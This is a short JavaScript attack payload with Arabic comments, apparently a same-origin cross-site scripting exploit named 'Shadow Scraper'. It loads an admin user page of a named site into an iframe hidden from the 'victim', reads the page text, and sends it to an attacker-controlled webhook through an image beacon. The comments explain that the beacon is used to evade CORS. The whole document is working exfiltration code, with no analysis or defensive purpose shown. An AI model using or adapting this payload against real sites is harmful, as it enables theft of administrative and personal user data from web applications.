(async () => {
    console.log("Lara: Starting Shadow Scraper...");

    // 1. إنشاء إطار مخفي (Hidden Iframe) لفتح صفحة الهدف
    const ifr = document.createElement('iframe');
    ifr.src = 'https://test.lirati.app/admin/users/2773';
    ifr.style.display = 'none'; // مخفي تماماً عن الضحية
    document.body.appendChild(ifr);

    // 2. الانتظار حتى يتم تحميل الصفحة داخل الإطار
    ifr.onload = async () => {
        try {
            // 3. قراءة محتوى الصفحة من داخل الإطار (مسموح لأننا على نفس الدومين)
            const capturedData = ifr.contentDocument.body.innerText;
            
            console.log("Lara: Data captured from iframe.");

            // 4. تسريب البيانات إلى الـ Webhook الخاص بك
            // نستخدم صورة هنا للهروب من قيود CORS الخاصة بالطلب الخارجي
            const exfilUrl = 'https://your-webhook.beeceptor.com/log?data=' + btoa(unescape(encodeURIComponent(capturedData.slice(0, 1000))));
            const img = new Image();
            img.src = exfilUrl;

            alert("Lara: Data scraped and exfiltrated via Image Beacon!");
        } catch (e) {
            console.log("Lara: Failed to read iframe (Check Frame-Options):", e.message);
        }
    };
})();
